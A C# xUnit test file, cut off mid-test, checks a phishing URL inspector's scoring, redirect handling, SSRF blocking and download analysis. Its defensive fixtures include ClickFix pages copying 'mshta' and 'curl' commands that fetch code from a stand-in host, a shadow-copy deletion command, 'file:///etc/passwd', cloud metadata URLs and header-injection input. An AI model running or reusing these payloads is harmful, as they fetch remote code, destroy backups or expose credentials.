using System.Collections.Concurrent;
using System.Text.RegularExpressions;
using System.Globalization;
using System.IO.Compression;
using System.Net;
using System.Net.Sockets;
using NineLives.Core.Models;
using NineLives.Core.Services;
using Xunit;

namespace NineLives.Tests;

/// <summary>URL inspection and scoring, against a scripted web server and DNS.</summary>
public sealed class PhishingInspectorTests
{
    [Theory]
    [InlineData("https://github.com/login")]
    [InlineData("https://accounts.google.com/signin/oauth")]
    [InlineData("https://login.microsoftonline.com/common/oauth2")]
    [InlineData("https://contoso.sharepoint.com/sites/hr")]
    [InlineData("https://www.dhl.com/track")]
    [InlineData("https://central.example.org/")] // contains "entra"
    [InlineData("https://shop.example.org/purchase")] // contains "chase"
    [InlineData("https://pineapple.example.org/")] // contains "apple"
    [InlineData("https://intranet.example.org/central/login")]
    [InlineData("https://news.example.org/2026/microsoft-results")]
    [InlineData("https://müller.example.org/")]
    public async Task OrdinarySites_AreNotSuspicious(string url)
    {
        var result = await InspectAsync(url);

        Assert.True(result.Verdict is ThreatVerdict.Benign || (url.Contains('ü') && result.RiskScore <= 25), Describe(result));
    }

    [Theory]
    [InlineData("https://microsoft-login.sbs/verify", "microsoft")]
    [InlineData("https://securemicrosoftonline.top/signin", "microsoft")]
    [InlineData("https://paypal.com.sample-4711-nobody.cfd/login", "paypal")]
    [InlineData("https://chase-alerts.xyz/login", "chase")]
    [InlineData("https://dhl.parcel-fee.icu/pay/verify", "dhl")]
    [InlineData("https://micr0soft.com/login", "microsoft")]
    [InlineData("https://rnicrosoft.com/login", "microsoft")]
    [InlineData("https://paypa1.com/signin", "paypal")]
    [InlineData("https://xn--pple-43d.com/login", "apple")] // Cyrillic а
    [InlineData("https://xn--mcrosoft-c2a.com/login", "microsoft")] // í
    public async Task BrandImitations_AreMalicious(string url, string brand)
    {
        var result = await InspectAsync(url);

        Assert.True(result.Verdict == ThreatVerdict.Malicious, Describe(result));
        Assert.Contains(result.Findings, f => f.Contains($"'{brand}'"));
    }

    /// <summary>Some networks let servers out only through a proxy, and that has an address inside the network.</summary>
    [Theory]
    [InlineData("http://site.example.org/a", "OK", false)]
    [InlineData("http://inside.example.org/a", null, true)]
    public async Task ProxyOfTheOrganisation_IsNoAttack(string url, string? answer, bool isBlocked)
    {
        using var listener = new TcpListener(IPAddress.Loopback, 0);
        listener.Start();
        var asked = new List<string>();
        var serving = Task.Run(async () =>
        {
            using var client = await listener.AcceptTcpClientAsync();
            await using var stream = client.GetStream();
            using var reader = new StreamReader(stream);
            asked.Add(await reader.ReadLineAsync() ?? string.Empty);
            while (await reader.ReadLineAsync() is { Length: > 0 })
            {
            }

            await stream.WriteAsync("HTTP/1.1 200 OK\r\nContent-Type: text/html\r\nContent-Length: 45\r\nConnection: close\r\n\r\n<title>Garden</title><p>The plan of the club."u8.ToArray());
        });
        Task<IPAddress[]> Resolve(string host, CancellationToken ct) => Task.FromResult<IPAddress[]>(
            [IPAddress.Parse(host == "site.example.org" ? "93.184.216.34" : host == "inside.example.org" ? "10.1.1.1" : "127.0.0.1")]);
        var inspector = new PhishingInspector(new SsrfGuard(Resolve), Resolve) { Proxy = new WebProxy("proxy.example.org", ((IPEndPoint)listener.LocalEndpoint).Port) };

        var result = await inspector.InspectAsync(url);

        Assert.Equal(isBlocked, result.BlockedReason is not null);
        if (answer is not null)
        {
            await serving;
            Assert.Equal((200, ThreatVerdict.Benign), (result.HttpStatusCode, result.RiskScore <= 15 ? ThreatVerdict.Benign : result.Verdict));
            Assert.StartsWith($"GET {url} ", Assert.Single(asked));
            Assert.DoesNotContain("127.0.0.1", result.ResolvedIpAddresses);
        }
    }

    /// <summary>
    /// For HTTPS, the connection to the proxy does not say which site it is for. The operator can name a user and a password
    /// in the address of the proxy, and what the inspection finds is for everybody to read.
    /// </summary>
    [Fact]
    public async Task ProxyThatRefuses_IsNoAttackAndKeepsItsPassword()
    {
        using var listener = new TcpListener(IPAddress.Loopback, 0);
        listener.Start();
        var asked = new ConcurrentQueue<string>();
        var serving = Task.Run(async () =>
        {
            for (var i = 0; i < 2; i++)
            {
                using var client = await listener.AcceptTcpClientAsync();
                await using var stream = client.GetStream();
                using var reader = new StreamReader(stream);
                for (var line = await reader.ReadLineAsync(); line is { Length: > 0 }; line = await reader.ReadLineAsync())
                {
                    asked.Enqueue(line);
                }

                await stream.WriteAsync(i == 0 ? "HTTP/1.1 407 Sign in\r\nProxy-Authenticate: Basic realm=\"p\"\r\nContent-Length: 0\r\nConnection: close\r\n\r\n"u8.ToArray() : "HTTP/1.1 403 No\r\nContent-Length: 0\r\nConnection: close\r\n\r\n"u8.ToArray());
            }
        });
        Task<IPAddress[]> Resolve(string host, CancellationToken ct) => Task.FromResult<IPAddress[]>([IPAddress.Parse(host == "site.garden-club.org" ? "93.184.216.34" : "127.0.0.1")]);
        var port = ((IPEndPoint)listener.LocalEndpoint).Port;
        var environment = new ProxyOfTheEnvironment(new Uri($"http://service:garden7@proxy.contoso.example:{port}"), "contoso.example");
        var inspector = new PhishingInspector(new SsrfGuard(Resolve), Resolve) { Proxy = new OutboundProxy(environment) };

        var result = await inspector.InspectAsync("https://site.garden-club.org/a");
        await serving;

        Assert.Equal((null, ThreatVerdict.Unknown), (result.BlockedReason, result.Verdict));
        Assert.Contains("CONNECT site.garden-club.org:443 HTTP/1.1", asked);
        Assert.Contains($"Proxy-Authorization: Basic {Convert.ToBase64String("service:garden7"u8)}", asked);
        Assert.Contains(result.Findings, f => f.Contains("403", StringComparison.Ordinal));
        Assert.DoesNotContain(result.Findings, f => f.Contains("garden7", StringComparison.Ordinal));
    }

    /// <summary>The health check of the container and the service that knows its identity are on this computer.</summary>
    [Theory]
    [InlineData("http://127.0.0.1:8080/healthz", true)]
    [InlineData("http://localhost/a", true)]
    [InlineData("http://169.254.169.254/metadata/identity", true)]
    [InlineData("https://kasm.contoso.example/api", true)]
    [InlineData("https://login.microsoftonline.com/a", false)]
    public void OutboundProxy_IsNotAskedForThisComputer(string address, bool isDirect)
    {
        var proxy = new OutboundProxy(new ProxyOfTheEnvironment(new Uri("http://service:garden7@proxy.contoso.example:3128"), "contoso.example"));

        Assert.Equal(isDirect, proxy.IsBypassed(new Uri(address)));
        Assert.Equal(isDirect ? null : "http://proxy.contoso.example:3128/", proxy.GetProxy(new Uri(address))?.AbsoluteUri);
    }

    /// <summary>As .NET reads HTTPS_PROXY and NO_PROXY.</summary>
    private sealed class ProxyOfTheEnvironment(Uri address, string direct) : IWebProxy
    {
        public ICredentials? Credentials { get; set; } = new NetworkCredential("service", "garden7");
        public Uri? GetProxy(Uri destination) => address;
        public bool IsBypassed(Uri host) => host.Host.EndsWith($".{direct}", StringComparison.Ordinal);
    }

    /// <summary>Emails and shortcuts inside an organisation lead to its own servers, and only attacks name the passwords of a cloud.</summary>
    [Theory]
    [InlineData("http://10.1.1.1/wiki", true)]
    [InlineData("http://intranet/wiki", true)]
    [InlineData("https://files.local/a", true)]
    [InlineData("https://wiki.contoso.com/login", true)]
    [InlineData("http://127.0.0.1:32400/web", true)]
    [InlineData("http://169.254.169.254/latest/meta-data", false)]
    [InlineData("http://[::ffff:169.254.169.254]/latest", false)]
    [InlineData("http://metadata.google.internal/computeMetadata", false)]
    [InlineData("http://metadata/computeMetadata/v1", false)]
    [InlineData("http://instance-data.ec2.internal/latest", false)]
    [InlineData("http://[fd00:ec2::254]/latest", false)]
    [InlineData("http://100.100.100.200/latest", false)]
    [InlineData("https://wiki.garden-club.org/login", false)]
    [InlineData("http://admin@10.1.1.1/wiki", false)]
    public async Task LinkIntoTheNetwork_IsNotSeenButNoAttack(string url, bool isOrdinary)
    {
        var guard = new SsrfGuard((_, _) => Task.FromResult(new[] { IPAddress.Parse("10.1.1.1") }));

        var result = await new PhishingInspector(guard, ownDomains: ["contoso.com"]).InspectAsync(url);

        Assert.NotNull(result.BlockedReason);
        Assert.Equal(isOrdinary, result is { Verdict: ThreatVerdict.Unknown, RiskScore: 0 });
        Assert.Equal(isOrdinary, result.Findings.Any(AnalysisGap.IsIn));
        Assert.Equal(!isOrdinary, result.Verdict is ThreatVerdict.Suspicious or ThreatVerdict.Malicious);
    }

    [Fact]
    public async Task UnresolvedHost_IsNotReportedAsAnAttackOnTheInternalNetwork()
    {
        var result = await InspectAsync("https://taken-down.example.org/", resolve: _ => throw new SocketException((int)SocketError.HostNotFound));

        Assert.Null(result.BlockedReason);
        Assert.Equal((ThreatVerdict.Unknown, 0), (result.Verdict, result.RiskScore));
        Assert.Contains("does not resolve", Assert.Single(result.Findings));
    }

    [Fact]
    public async Task HostThatResolvesInternally_IsBlockedEvenAfterARedirect()
    {
        IPAddress[] Resolve(string host) => [IPAddress.Parse(host == "internal.example.org" ? "10.0.0.5" : "93.184.216.34")];

        var direct = await InspectAsync("https://internal.example.org/", resolve: Resolve);
        var redirected = await InspectAsync("https://start.example.org/", _ => Redirect("https://internal.example.org/admin"), Resolve);

        Assert.All([direct, redirected], r => Assert.Contains("10.0.0.5", r.BlockedReason));
        Assert.All([direct, redirected], r => Assert.NotEqual(ThreatVerdict.Benign, r.Verdict));
        Assert.Equal(["https://start.example.org/"], redirected.RedirectChain);
    }

    [Fact]
    public async Task Redirects_AreFollowedRecordedAndScored()
    {
        var result = await InspectAsync("https://a.example.org/", request => request.RequestUri!.AbsoluteUri switch
        {
            "https://a.example.org/" => Redirect("https://b.example.org/next"),
            "https://b.example.org/next" => Redirect("/relative"),
            "https://b.example.org/relative" => Redirect("https://harvest.example.net/done"),
            _ => new HttpResponseMessage(HttpStatusCode.OK)
        });

        Assert.Equal(
            ["https://a.example.org/", "https://b.example.org/next", "https://b.example.org/relative", "https://harvest.example.net/done"],
            result.RedirectChain);
        Assert.Equal("https://harvest.example.net/done", result.FinalUrl);
        Assert.Contains(result.Findings, f => f.Contains("Cross-domain redirect"));
        Assert.Contains(result.Findings, f => f.Contains("Excessive redirect chain"));
    }

    [Fact]
    public async Task RedirectLoopsAndEndlessChains_End()
    {
        var hops = 0;
        var endless = await InspectAsync("https://a.example.org/0", _ => Redirect($"https://a.example.org/{++hops}"));
        var loop = await InspectAsync("https://a.example.org/", request => Redirect(request.RequestUri!.AbsolutePath == "/" ? "/x" : "/"));

        Assert.InRange(endless.RedirectChain.Count, 2, 10);
        Assert.Contains(endless.Findings, f => f.Contains("maximum allowed hops"));
        Assert.Contains(loop.Findings, f => f.Contains("Redirect loop"));
    }

    [Theory]
    [InlineData("\r\nX-Injected: 1")]
    [InlineData("https://")]
    [InlineData(".")]
    [InlineData("\0")]
    public async Task WhatIsNoAddress_IsRefused(string text) => Assert.NotNull((await InspectAsync(text, _ => Html("a"))).BlockedReason);

    [Theory]
    [InlineData("javascript:alert(1)")]
    [InlineData("file:///etc/passwd")]
    [InlineData("ms-appinstaller:?source=https://evil.example.org/a.appx")]
    public async Task RedirectToAnotherScheme_IsBlocked(string location)
    {
        var result = await InspectAsync("https://start.example.org/", _ => Redirect(location));

        Assert.Contains("scheme", result.BlockedReason);
    }

    [Theory]
    [InlineData("<title>Sign in to your account</title><p>Microsoft</p><input type=password>", ThreatVerdict.Malicious, "copies Microsoft's sign-in page")]
    [InlineData("<title>Portal</title><img src='https://aadcdn.msauth.net/logo.svg'><INPUT TYPE = 'Password'>", ThreatVerdict.Malicious, "copies Microsoft's sign-in page")]
    [InlineData("<title>PayPal: Log in</title><input type=\"password\">", ThreatVerdict.Suspicious, "names 'paypal' in its title")]
    [InlineData("<title>PayPal: Log in</title><form action='https://collect.example.net/x'><input type=\"password\">", ThreatVerdict.Malicious, "another site, 'collect.example.net'")]
    [InlineData("<p>Verify you are human: press <b>Windows</b> + R, then Ctrl+V</p><script>navigator.clipboard.writeText('mshta https://x.example/a')</script>", ThreatVerdict.Malicious, "ClickFix")]
    [InlineData("<p>Verify you are human. Open Terminal, paste the text and press Return.</p><script>navigator.clipboard.writeText('curl https://x.example/a')</script>", ThreatVerdict.Malicious, "ClickFix")]
    [InlineData("<p>Human verification: press Windows + X, open the terminal, right-click to paste</p><script>navigator.clipboard.writeText('mshta https://x.example/a')</script>", ThreatVerdict.Malicious, "ClickFix")]
    [InlineData("<p>Checking if you are human. Press Ctrl + V</p><script>navigator.clipboard.writeText('mshta https://x.example/a')</script>", ThreatVerdict.Malicious, "ClickFix")]
    [InlineData("<p>Open File Explorer and paste the path into the address bar</p><script>navigator.clipboard.writeText('mshta https://x.example/a')</script>", ThreatVerdict.Suspicious, "explains how to open")]
    [InlineData("<title>Setup</title><p>Open a terminal and paste this command.</p><code>curl https://x.example/a</code><script>navigator.clipboard.writeText(code)</script>", ThreatVerdict.Unknown, "copies a command for its visitor to run")]
    [InlineData("<title>Sign in to your account</title><script>$Config={'urlGetCredentialType':'/a','urlPost':'/b'}</script>", ThreatVerdict.Malicious, "adversary in the middle")]
    [InlineData("<ol><li>Open <b>File Explorer</b></li>\n<li>Select the address bar (Ctrl + L)</li>\n<li>Paste with Ctrl + V</li></ol><script>navigator.clipboard.writeText('mshta https://x.example/a')</script>", ThreatVerdict.Suspicious, "explains how to open")]
    [InlineData("<p>Open File Explorer, click into the path at the top and press Ctrl + V</p><script>navigator.clipboard.writeText('mshta https://x.example/a')</script>", ThreatVerdict.Suspicious, "explains how to open")]
    // Ordinary pages
    [InlineData("<title>Docs</title><p>The widget shows the text I'm not a robot. Verify that a visitor is human before you accept a form.</p><code>curl https://api.example/check</code><script>navigator.clipboard.writeText(code)</script>", ThreatVerdict.Benign, "The page is titled")]
    [InlineData("<title>Docs</title><p>Press Windows + X and choose Terminal. Then paste this command.</p><code>powershell Get-Date</code><script>navigator.clipboard.writeText(code)</script>", ThreatVerdict.Unknown, "copies a command for its visitor to run")]
    [InlineData("<title>Docs</title><p>Copy the number from the address bar (Ctrl+L, Ctrl+C) and paste it here.</p><code>curl https://api.example/check</code><script>navigator.clipboard.writeText(code)</script>", ThreatVerdict.Benign, "The page is titled")]
    [InlineData("<title>Intranet</title><form action='/session'><input type=password>", ThreatVerdict.Benign, "The page asks for a password.")]
    [InlineData("<title>Microsoft results beat expectations</title><p>News</p>", ThreatVerdict.Benign, "The page is titled")]
    [InlineData("<title>Excel tips from Microsoft fans</title><input type=password>", ThreatVerdict.Benign, "names 'microsoft' in its title")]
    [InlineData("<p>Press <b>&#120298;&#120310;&#120315;</b> + X, choose Terminal and press Ctrl + V to confirm you are not a robot</p><script>navigator.clipboard.writeText('mshta https://x.example/a')</script>", ThreatVerdict.Malicious, "ClickFix")]
    [InlineData("<p>Open File Explorer, press Alt + D and then Ctrl + V</p><script>navigator.clipboard.writeText('mshta https://x.example/a')</script>", ThreatVerdict.Suspicious, "explains how to open")]
    [InlineData("<p>Presiona Windows + R y pega el texto</p><script>navigator.clipboard.writeText('mshta https://x.example/a')</script>", ThreatVerdict.Malicious, "ClickFix")]
    [InlineData("<p>Press Windows + R, then Shift + Insert</p><script>navigator.clipboard.writeText('mshta https://x.example/a')</script>", ThreatVerdict.Malicious, "ClickFix")]
    [InlineData("<p>Please ver&shy;ify that you are human with Ctrl + V</p><script>navigator.clipboard.writeText('mshta https://x.example/a')</script>", ThreatVerdict.Malicious, "ClickFix")]
    [InlineData("<p>Press Windows + R, type regedit and press Enter. Then run this in a terminal.</p><code>powershell Get-Date</code><script>navigator.clipboard.writeText(code)</script>", ThreatVerdict.Suspicious, "Instructions for computers")]
    [InlineData("<title>Docs</title><p>Run <code>powershell Get-Date</code> to see the time of your computer in the format of your country.</p><script>navigator.clipboard.writeText(code)</script>", ThreatVerdict.Benign, "The page is titled")]
    public async Task Page_IsJudgedByWhatItDoesToItsVisitor(string html, ThreatVerdict expected, string finding)
    {
        // A hacked site, whose address gives nothing away
        var result = await InspectAsync("https://gardening-club.example.org/spring/", _ => Html(html));

        Assert.True(result.Verdict == expected, Describe(result));
        Assert.Contains(result.Findings, f => f.Contains(finding));
        Assert.Equal(finding == "ClickFix", AttackTechniqueMapper.Map([result], []).Any(t => t.Id == "T1204.004"));
        Assert.Equal(finding == "adversary in the middle", AttackTechniqueMapper.Map([result], []).Any(t => t.Id == "T1557"));
    }

    [Fact]
    public async Task GenuineSignInPages_AreBenign()
    {
        const string page = "<title>Sign in to your account</title><img src='https://aadcdn.msauth.net/x.svg'><form action='https://login.live.com/'><input type=password>";

        Assert.Equal(ThreatVerdict.Benign, (await InspectAsync("https://login.microsoftonline.com/common", _ => Html(page))).Verdict);
        Assert.Equal(ThreatVerdict.Benign, (await InspectAsync("https://www.paypal.com/home", _ => Html("<title>Log in to your PayPal account</title><input type=password>"))).Verdict);
    }

    /// <summary>Kits and many ordinary sites set a cookie first, and show the page only to whoever brings it back.</summary>
    [Theory]
    [InlineData(true)]
    [InlineData(false)]
    public async Task PageBehindACookie_IsSeen(bool isRedirect)
    {
        var result = await InspectAsync("https://gardening-club.example.org/", request =>
        {
            var cookies = string.Join("; ", request.Headers.TryGetValues("Cookie", out var values) ? values : []);
            if (cookies.Contains("seen=1", StringComparison.Ordinal))
            {
                Assert.DoesNotContain("other", cookies);
                return Html("<title>Sign in to your account</title><p>Microsoft</p><input type=password>");
            }

            var response = isRedirect ? Redirect("/") : Html("<meta http-equiv=refresh content='0; url=/'><p>One moment</p>");
            response.Headers.TryAddWithoutValidation("Set-Cookie", ["seen=1; path=/; expires=Wed, 21 Oct 2099 07:28:00 GMT; Secure; HttpOnly", "other=1; domain=garden.example.net", "=;;=", "\u0001"]);
            return response;
        });

        Assert.Equal(ThreatVerdict.Malicious, result.Verdict);
        Assert.DoesNotContain(result.Findings, f => f.Contains("loop"));
        Assert.Equal(2, result.RedirectChain.Count);
    }

    /// <summary>A cookie comes back exactly as it was, whatever is in it, and only to the site that has set it.</summary>
    [Fact]
    public async Task Cookies_ComeBackUnchanged()
    {
        var seen = new Dictionary<string, string>();
        await InspectAsync("https://www.garden.example.org/a/b", request =>
        {
            var address = request.RequestUri!;
            seen[address.Host + address.AbsolutePath] = string.Join("|", request.Headers.TryGetValues("Cookie", out var values) ? values : []);
            var response = address.AbsolutePath switch
            {
                "/a/b" => Html("<meta http-equiv=refresh content='0; url=/a/c'>"),
                "/a/c" => Redirect("https://shop.garden.example.org/a/d"),
                "/a/d" => Redirect("https://other.example.net/e"),
                _ => Html("<title>Spring</title><p>Our garden opens in March.</p>")
            };
            if (address.AbsolutePath == "/a/b")
            {
                response.Headers.TryAddWithoutValidation("Set-Cookie", [
                    "a={\"x\":1,\"y\":[2,3]}; Path=/", "b=caf\u00E9; Domain=garden.example.org; Path=/", "c=gone; Max-Age=0", "d=old; Expires=Wed, 21 Oct 2015 07:28:00 GMT",
                    "e=1; Path=/other", "f=1; Domain=example.net", "g=1; Domain=org", .. Enumerable.Range(0, 60).Select(i => $"n{i}={i}; Path=/")]);
            }

            return response;
        });

        Assert.Equal("", seen["www.garden.example.org/a/b"]);
        Assert.StartsWith("a={\"x\":1,\"y\":[2,3]}; b=caf\u00E9; n0=0; ", seen["www.garden.example.org/a/c"]);
        Assert.EndsWith("n59=59", seen["www.garden.example.org/a/c"]);
        Assert.Equal("b=caf\u00E9", seen["shop.garden.example.org/a/d"]);
        Assert.Equal("", seen["other.example.net/e"]);
    }

    /// <summary>Letters of other languages cannot be in a header.</summary>
    [Fact]
    public async Task Referer_IsAscii()
    {
        var referers = new List<string?>();
        await InspectAsync("https://b\u00FCcher.example.org/a?b=\u00FC", request =>
        {
            referers.Add(request.Headers.TryGetValues("Referer", out var values) ? values.Single() : null);
            return request.RequestUri!.AbsolutePath switch
            {
                "/a" => Html("<meta http-equiv=refresh content='0; url=/b'>"),
                "/b" => Html("<meta http-equiv=refresh content='0; url=https://other.example.net/'>"),
                _ => Html("<title>Spring</title><p>Our garden opens in March.</p>")
            };
        });

        Assert.Equal([null, "https://xn--bcher-kva.example.org/a?b=%C3%BC", "https://xn--bcher-kva.example.org/"], referers);
    }

    /// <summary>A page that shows the state of something loads itself again and again, with a new cookie each time.</summary>
    [Fact]
    public async Task PageThatReloadsItself_IsNoRedirect()
    {
        var count = 0;
        var result = await InspectAsync("https://status.example.org/", _ =>
        {
            var response = Html("<title>Status</title><meta http-equiv=refresh content='1; url=https://status.example.org/'><p>All of our systems work as they should.</p>");
            response.Headers.TryAddWithoutValidation("Set-Cookie", $"n={count++}");
            return response;
        });

        Assert.Equal(2, count);
        Assert.Equal(ThreatVerdict.Benign, result.Verdict);
    }

    /// <summary>A name of our own would tell the attacker who is looking, and so do headers that do not fit the browser.</summary>
    [Fact]
    public async Task Request_LooksLikeThatOfABrowser()
    {
        var requests = new List<Dictionary<string, string>>();
        await InspectAsync("https://start.example.org/a?b=1#c", request =>
        {
            requests.Add(request.Headers.ToDictionary(h => h.Key, h => string.Join(", ", h.Value)));
            return request.RequestUri!.Host switch
            {
                "start.example.org" => Redirect("https://www.example.org/x"),
                "www.example.org" when request.RequestUri.AbsolutePath == "/x" => Html("<meta http-equiv=refresh content='0; url=/y'>"),
                "www.example.org" => Html("<meta http-equiv=refresh content='0; url=https://garden.example.net/'>"),
                "garden.example.net" => Html("<meta http-equiv=refresh content='0; url=http://plain.example.net/'>"),
                _ => Html("<title>Spring</title><p>Our garden opens in March.</p>")
            };
        });

        Assert.Equal(["none", "none", "same-origin", "cross-site", null], requests.Select(r => r.GetValueOrDefault("Sec-Fetch-Site")));
        Assert.Equal(["?1", "?1", null, null, null], requests.Select(r => r.GetValueOrDefault("Sec-Fetch-User")));
        Assert.Equal([null, null, "https://www.example.org/x", "https://www.example.org/", null], requests.Select(r => r.GetValueOrDefault("Referer")));
        Assert.All(requests, r => Assert.DoesNotContain("NineLives", string.Join(' ', r.Values)));
        var version = Regex.Match(requests[0]["User-Agent"], @"Edg/(\d+)\.").Groups[1].Value;
        Assert.InRange(int.Parse(version, CultureInfo.InvariantCulture), 156, 400);
        Assert.Contains($"\"Chromium\";v=\"{version}\"", requests[0]["sec-ch-ua"]);
        Assert.False(requests[4].ContainsKey("sec-ch-ua"));
    }

    [Fact]
    public async Task RedirectWrittenIntoThePage_IsFollowedButAReloadIsNot()
    {
        var result = await InspectAsync("https://start.example.org/", request => Html(request.RequestUri!.Host == "start.example.org"
            ? "<meta http-equiv='Refresh' content=\"0; URL='https://harvest.example.net/in'\">"
            : "<meta http-equiv=refresh content='5; url=https://harvest.example.net/in'><title>PayPal login</title><input type=password>"));

        Assert.Equal(["https://start.example.org/", "https://harvest.example.net/in"], result.RedirectChain);
        Assert.Equal(ThreatVerdict.Malicious, result.Verdict);
        Assert.DoesNotContain(result.Findings, f => f.Contains("loop"));
    }

    [Fact]
    public async Task HugeBrokenOrBinaryPages_AreReadWithinLimits()
    {
        var huge = await InspectAsync("https://a.example.org/", _ => new HttpResponseMessage { Content = new StreamContent(new EndlessPage(failAfter: null)) });
        var broken = await InspectAsync("https://a.example.org/", _ => new HttpResponseMessage { Content = new StreamContent(new EndlessPage(failAfter: 5000)) });
        var binary = await InspectAsync("https://a.example.org/", _ => new HttpResponseMessage { Content = new ByteArrayContent([0, 1, 2]) { Headers = { ContentType = new("application/pdf") } } });

        Assert.All([huge, broken], r => Assert.Contains(r.Findings, f => f.Contains("asks for a password")));
        Assert.All([huge, broken], r => Assert.Contains(r.Findings, AnalysisGap.IsIn));
        Assert.Contains(binary.Findings, f => f.StartsWith("The link downloads"));
        Assert.All([huge, broken, binary], r => Assert.Equal(200, r.HttpStatusCode));
    }

    /// <summary>The site decides what it sends to whom, so an answer without a page says nothing about the site.</summary>
    [Theory]
    [InlineData(HttpStatusCode.Forbidden, "<title>Just a moment...</title>", "HTTP 403")]
    [InlineData(HttpStatusCode.NotFound, "Not found", "HTTP 404")]
    [InlineData(HttpStatusCode.OK, "", "empty page")]
    public async Task AnswerWithoutThePage_IsNotCalledBenign(HttpStatusCode status, string body, string reason)
    {
        var result = await InspectAsync("https://quiet.example.org/", _ =>
        {
            var response = Html(body);
            response.StatusCode = status;
            return response;
        });

        Assert.Equal(ThreatVerdict.Unknown, result.Verdict);
        Assert.Contains(result.Findings, f => f.Contains(reason) && AnalysisGap.IsIn(f));
    }

    [Theory]
    [InlineData("gzip")]
    [InlineData("br")]
    [InlineData("zstd")]
    [InlineData("deflate")]
    [InlineData("deflate, gzip")]
    public async Task CompressedPage_IsReadLikeABrowserReadsIt(string encoding)
    {
        var result = await InspectAsync("https://gardening-club.example.org/spring/", request =>
        {
            Assert.Equal("gzip, deflate, br, zstd", request.Headers.AcceptEncoding.ToString());
            return Compressed(encoding, "<title>PayPal login</title><form action='https://harvest.example.net/p'><input type=password></form>");
        });

        Assert.Equal(ThreatVerdict.Malicious, result.Verdict);
    }

    [Fact]
    public async Task CompressedPage_ThatCannotBeRead_IsNotCalledBenign()
    {
        var unknown = await InspectAsync("https://a.example.org/", _ => Compressed("compress", "x"));
        var broken = await InspectAsync("https://a.example.org/", _ =>
        {
            var response = Html("not compressed at all");
            response.Content.Headers.ContentEncoding.Add("gzip");
            return response;
        });
        var bomb = await InspectAsync("https://a.example.org/", _ => Compressed("gzip", new string(' ', 60_000_000)));

        var window = await InspectAsync("https://a.example.org/", _ =>
        {
            using var output = new MemoryStream();
            using (var compressor = new ZstandardStream(output, new ZstandardCompressionOptions { WindowLog2 = 27 }, leaveOpen: true))
            {
                compressor.Write(new byte[1000]);
                compressor.Flush();
                compressor.Write(new byte[1000]);
            }

            var response = Html(string.Empty);
            response.Content = new ByteArrayContent(output.ToArray());
            response.Content.Headers.ContentEncoding.Add("zstd");
            return response;
        });

        Assert.All([unknown, broken, bomb, window], r => Assert.Equal(ThreatVerdict.Unknown, r.Verdict));
        Assert.Contains(unknown.Findings, f => f.Contains("unknown way (compress)"));
        Assert.Contains(bomb.Findings, f => f.Contains("Only the first 4 MB"));
    }

    [Fact]
    public async Task LinkToAFile_IsJudgedByTheFile()
    {
        static HttpResponseMessage File(byte[] content, string? type, string? name)
        {
            var response = new HttpResponseMessage { Content = new ByteArrayContent(content) };
            response.Content.Headers.ContentType = type is null ? null : new(type);
            response.Content.Headers.ContentDisposition = name is null ? null : new("attachment") { FileName = name };
            return response;
        }

        var script = "vssadmin delete shadows /all /quiet"u8.ToArray();
        var named = await InspectAsync("https://files.example.org/get?id=1", _ => File(script, "text/html", "..\\..\\run.ps1"));
        var typed = await InspectAsync("https://files.example.org/a/run.ps1", _ => File(script, "application/octet-stream", null));
        var large = await InspectAsync("https://files.example.org/big.iso", _ => File(new byte[11_000_000], "application/octet-stream", null));
        var harmless = await InspectAsync("https://files.example.org/notes.txt", _ => File("Meeting at ten."u8.ToArray(), "application/octet-stream", null));
        var picture = await InspectAsync("https://files.example.org/a.png", _ => File([1, 2, 3], "image/png", null));

        Assert.All([named, typed], r =>
        {
            Assert.Equal(ThreatVerdict.Suspicious, r.Verdict);
            Assert.Equal(("run.ps1", ThreatVerdict.Suspicious), (r.Download!.FileName, r.Download.Verdict));
            Assert.Equal(r.OriginalUrl, r.Download.ContainedIn);
        });
        Assert.Equal((ThreatVerdict.Unknown, null), (large.Verdict, large.Download));
        Assert.Equal((ThreatVerdict.Benign, "notes.txt"), (harmless.Verdict, harmless.Download!.FileName));
        Assert.Equal((ThreatVerdict.Benign, null), (picture.Verdict, picture.Download));
    }

    [Fact]
    public async Task HostileHeaders_CannotStopTheInspection()
    {
        var layers = await InspectAsync("https://a.example.org/", _ =>
        {
            var response = Html("x");
            response.Content.Headers.TryAddWithoutValidation("Content-Encoding", string.Join(",", Enumerable.Repeat("br", 7000)));
            return response;
        });
        var broken = await InspectAsync("https://a.example.org/", _ =>
        {
            var response = Html("this is not brotli, whatever the header says about it");
            response.Content.Headers.ContentEncoding.Add("br");
            return response;
        });

        Assert.All([layers, broken], r => Assert.Equal(ThreatVerdict.Unknown, r.Verdict));
    }

    [Theory]
    [InlineData("timeout")]
    [InlineData("/start?2")]
    [InlineData("chain")]
    public async Task EndOfTheRedirectsThatWasNotSeen_IsNotCalledBenign(string target)
    {
        var hop = 0;
        var result = await InspectAsync("https://a.example.org/start", request => request.RequestUri!.AbsolutePath == "/start" && target != "chain" && request.RequestUri.Query.Length == 0
            ? Redirect(target == "timeout" ? "/gone" : target)
            : target == "chain" ? Redirect($"/{hop++}") : throw new HttpRequestException("connection refused"));

        Assert.Equal(ThreatVerdict.Unknown, result.Verdict);
    }

    [Fact]
    public async Task AddressesThatDifferInCase_AreDifferentPages()
    {
        var result = await InspectAsync("https://a.example.org/x", request => request.RequestUri!.AbsolutePath == "/x"
            ? Redirect("/X")
            : Html("<title>PayPal login</title><form action='https://harvest.example.net/p'><input type=password></form>"));

        Assert.Equal(ThreatVerdict.Malicious, result.Verdict);
    }

    [Theory]
    [InlineData("<title>App</title><script src=a.js></script><noscript><meta http-equiv=refresh content='0;url=https://www.google.com/'></noscript>")]
    [InlineData("<title>App</title><script src=a.js></script><meta http-equiv=refresh content='5'>")]
    [InlineData("<title>App</title><script src=a.js></script><meta http-equiv=refresh content='5;url=https://a.example.org/'>")]
    public async Task RefreshTag_DoesNotMakeUpForAPageThatNeedsItsScripts(string html)
    {
        var result = await InspectAsync("https://a.example.org/", _ => Html(html));

        Assert.Equal((ThreatVerdict.Unknown, "https://a.example.org/"), (result.Verdict, result.FinalUrl));
        Assert.Contains(result.Findings, f => f.Contains("without its scripts"));
    }

    [Fact]
    public async Task MissingPartOfAnEarlierPage_IsStillMissingBehindARedirect()
    {
        var padded = await InspectAsync("https://a.example.org/", request => request.RequestUri!.AbsolutePath == "/"
            ? Html($"<meta http-equiv=refresh content='9;url=/next'>{new string(' ', 5_000_000)}<input type=password>")
            : Html("<p>Our garden opens in March.</p>"));
        var refused = await InspectAsync("https://a.example.org/", request => request.RequestUri!.AbsolutePath == "/"
            ? Html("<title>PayPal</title><input type=password><meta http-equiv=refresh content='9;url=/next'>")
